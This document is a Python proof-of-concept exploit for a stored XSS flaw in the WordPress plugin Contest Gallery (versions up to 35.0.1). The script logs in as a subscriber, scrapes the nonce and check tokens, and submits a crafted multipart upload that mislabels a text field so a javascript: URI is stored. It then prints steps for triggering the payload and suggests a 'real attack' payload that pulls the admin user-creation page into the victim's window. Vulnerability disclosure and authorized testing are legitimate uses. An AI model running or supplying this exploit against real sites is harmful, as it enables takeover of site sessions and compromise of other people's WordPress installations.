#!/usr/bin/env python3
"""
Contest Gallery <= 35.0.1 — Stored XSS via Upload Field-Type Confusion
PoC: Subscriber+ stores javascript: URI as url-f field type, executes on victim click.

Usage:
  pip install requests
  python3 poc.py --url http://target.com --username subscriber --password pass --gallery-id 1

For educational/authorized testing only.
"""

import argparse
import re
import sys
import requests

PAYLOAD = "javascript:opener.window.__cgxss=9//http"

# Minimal 1x1 transparent PNG
PNG_1PX = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
    "0000000d49444154789c626001000000ffff03000006000557bfabd40000000049454e44ae426082"
)


def log(msg):
    print(f"[*] {msg}")


def fail(msg):
    print(f"[-] {msg}")
    sys.exit(1)


def main():
    ap = argparse.ArgumentParser(description="Contest Gallery Stored XSS PoC")
    ap.add_argument("--url", required=True, help="Target WordPress URL (e.g. http://target.com)")
    ap.add_argument("--username", required=True, help="Subscriber username")
    ap.add_argument("--password", required=True, help="Subscriber password")
    ap.add_argument("--gallery-id", type=int, default=1, help="Gallery ID (default: 1)")
    ap.add_argument("--upload-page-id", type=int, default=None, help="Page ID with [cg_users_upload] shortcode")
    ap.add_argument("--field-id", type=int, default=3, help="Target text field ID (default: 3 = Title)")
    args = ap.parse_args()

    base = args.url.rstrip("/")
    s = requests.Session()

    # --- Step 1: Login as Subscriber ---
    log(f"Logging in as {args.username}...")
    r = s.post(f"{base}/wp-login.php", data={
        "log": args.username,
        "pwd": args.password,
        "wp-submit": "Log In",
        "redirect_to": f"{base}/wp-admin/",
        "testcookie": "1",
    })
    if "wordpress_logged_in" not in s.cookies.get_dict():
        fail("Login failed. Check credentials.")
    log("Logged in.")

    # --- Step 2: Find the upload page and extract nonce/check/field IDs ---
    log("Locating upload page...")
    # Try common page IDs or search
    upload_url = None
    for page_id in range(1, 50):
        r = s.get(f"{base}/?page_id={page_id}")
        if "cg_users_upload" in r.text or "cg1l_action" in r.text.lower():
            upload_url = f"{base}/?page_id={page_id}"
            log(f"Found upload page: {upload_url}")
            break
    
    if not upload_url:
        fail("Could not find upload page. Specify --upload-page-id.")
    
    r = s.get(upload_url)
    html = r.text
    
    # Extract cg_nonce from localized script
    nonce_match = re.search(r'"nonce"\s*:\s*"([a-f0-9]+)"', html)
    if not nonce_match:
        nonce_match = re.search(r'cg_nonce["\']?\s*[=:]\s*["\']([a-f0-9]+)["\']', html)
    if not nonce_match:
        fail("Could not extract cg_nonce from upload page.")
    nonce = nonce_match.group(1)
    log(f"Nonce: {nonce}")
    
    # Extract check hash
    check_match = re.search(r"name=['\"]check['\"]\s+id=['\"]cg_check['\"]\s+value=['\"]([^'\"]+)['\"]", html)
    if not check_match:
        check_match = re.search(r"id=['\"]cg_check['\"]\s+value=['\"]([^'\"]+)['\"]", html)
    if not check_match:
        fail("Could not extract check hash from upload page.")
    check = check_match.group(1)
    log(f"Check hash: {check}")
    
    # --- Step 3: Submit malicious upload with type confusion ---
    log(f"Submitting upload with type confusion (claiming 'url' on text field {args.field_id})...")
    log(f"Payload: {PAYLOAD}")
    
    files = {
        "data[0][]": ("test.png", PNG_1PX, "image/png"),
    }
    data = {
        "action": "post_cg_gallery_form_upload",
        "cg_nonce": nonce,
        "check": check,
        "GalleryID": str(args.gallery_id),
        "galeryIDuser": str(args.gallery_id),
        "cg_upload_action": "1",
        "form_input[0][]": ["url", str(args.field_id), "2", PAYLOAD],
    }
    
    # requests doesn't handle list values for same key natively in data dict
    # Build multipart manually
    boundary = "----PoCBoundary7MA4YWxkTrZu0gW"
    body = []
    
    def add_field(name, value):
        body.append(f"--{boundary}")
        body.append(f'Content-Disposition: form-data; name="{name}"')
        body.append("")
        body.append(str(value))
    
    add_field("action", "post_cg_gallery_form_upload")
    add_field("cg_nonce", nonce)
    add_field("check", check)
    add_field("GalleryID", args.gallery_id)
    add_field("galeryIDuser", args.gallery_id)
    add_field("cg_upload_action", "1")
    
    # File field
    body.append(f"--{boundary}")
    body.append('Content-Disposition: form-data; name="data[0][]"; filename="test.png"')
    body.append("Content-Type: image/png")
    body.append("")
    body.append(PNG_1PX)
    
    # form_input fields (the type confusion)
    for val in ["url", str(args.field_id), "2", PAYLOAD]:
        add_field("form_input[0][]", val)
    
    body.append(f"--{boundary}--")
    body.append("")
    
    # Flatten body (handle bytes for PNG)
    flat = b""
    for item in body:
        if isinstance(item, bytes):
            flat += item + b"\r\n"
        else:
            flat += item.encode() + b"\r\n"
    
    r = s.post(
        f"{base}/wp-admin/admin-ajax.php",
        data=flat,
        headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Origin": base,
            "Referer": upload_url,
        },
    )
    
    if r.status_code != 200:
        fail(f"Upload failed: HTTP {r.status_code}\n{r.text[:500]}")
    
    log(f"Upload response: HTTP {r.status_code}")
    log(f"Response: {r.text[:200]}")
    
    # --- Step 4: Instructions for trigger ---
    print()
    print("=" * 60)
    print("UPLOAD SUBMITTED. Now trigger the XSS:")
    print("=" * 60)
    print()
    print(f"1. Open the gallery page: {base}/?page_id=<gallery_page_id>")
    print("2. Type anything in the gallery SEARCH box (triggers JS re-render)")
    print("3. Click the entry title link")
    print("4. The payload executes: window.__cgxss === 9 on the gallery page")
    print()
    print("To verify in browser console after clicking:")
    print("  > window.__cgxss")
    print("  9")
    print()
    print("For a real attack, replace the payload with:")
    print("  javascript:fetch('/wp-admin/user-new.php',{credentials:'include'})")
    print("    .then(r=>r.text()).then(t=>opener.document.body.innerHTML=t)//http")


if __name__ == "__main__":
    main()
